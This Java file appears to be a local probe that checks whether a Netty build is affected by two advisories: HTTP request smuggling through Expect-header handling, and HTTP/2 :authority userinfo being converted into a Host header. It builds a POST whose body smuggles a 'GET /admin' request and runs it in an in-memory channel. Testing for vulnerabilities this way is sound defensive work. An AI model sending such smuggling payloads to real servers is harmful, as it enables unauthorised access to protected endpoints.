// Local probe for Netty GHSA-q5q7-jv2r-2vfm and GHSA-w424-c27v-r9mr. Author: Sandeep Belgavi.
// Synthetic bytes only; EmbeddedChannel, no sockets.
import io.netty.buffer.Unpooled;
import io.netty.channel.embedded.EmbeddedChannel;
import io.netty.handler.codec.http.*;
import io.netty.handler.codec.http2.*;
import io.netty.util.CharsetUtil;
import io.netty.util.ReferenceCountUtil;

public class ExpectProbe {
    static String run(String expect, String body, boolean closeOnFail, int max) {
        EmbeddedChannel ch = new EmbeddedChannel(new HttpRequestDecoder(), new HttpObjectAggregator(max, closeOnFail));
        String wire = "POST /orders HTTP/1.1\r\nHost: shop\r\nExpect: " + expect + "\r\nContent-Length: " + body.length() + "\r\n\r\n" + body;
        ch.writeInbound(Unpooled.copiedBuffer(wire, CharsetUtil.US_ASCII));
        StringBuilder sb = new StringBuilder();
        Object out;
        while ((out = ch.readOutbound()) != null) {
            if (out instanceof HttpResponse r) sb.append("response=").append(r.status().code())
                .append(" connClose=").append(r.headers().contains(HttpHeaderNames.CONNECTION, HttpHeaderValues.CLOSE, true)).append(' ');
            ReferenceCountUtil.release(out);
        }
        Object in;
        int n = 0;
        while ((in = ch.readInbound()) != null) {
            n++;
            if (in instanceof HttpRequest r) sb.append("inbound=").append(r.method()).append(' ').append(r.uri()).append(' ');
            ReferenceCountUtil.release(in);
        }
        sb.append("inboundCount=").append(n).append(" open=").append(ch.isOpen());
        try { ch.finishAndReleaseAll(); } catch (Exception e) { sb.append(" finish=").append(e.getClass().getSimpleName()); }
        return sb.toString();
    }

    public static void main(String[] a) throws Exception {
        String smuggled = "GET /admin HTTP/1.1\r\nHost: shop\r\n\r\n";
        String body = smuggled + "XXXX";
        System.out.println("netty=" + io.netty.util.Version.identify().get("netty-codec-http").artifactVersion());
        System.out.println("A 100-continue, CL over max(4), default aggregator: " + run("100-continue", body, false, 4));
        System.out.println("B unsupported Expect value, default aggregator:     " + run("x", body, false, 4096));
        System.out.println("C 100-continue, closeOnExpectationFailed=true:      " + run("100-continue", body, true, 4));
        // GHSA-w424: HTTP/2 :authority with userinfo converted to HTTP/1
        Http2Headers h2 = new DefaultHttp2Headers().method("GET").scheme("https").authority("returns.example@other.example").path("/admin");
        try {
            HttpRequest r = HttpConversionUtil.toHttpRequest(3, h2, true);
            System.out.println("D :authority userinfo -> Host: " + r.headers().get(HttpHeaderNames.HOST));
        } catch (Exception e) {
            System.out.println("D :authority userinfo -> rejected: " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
}
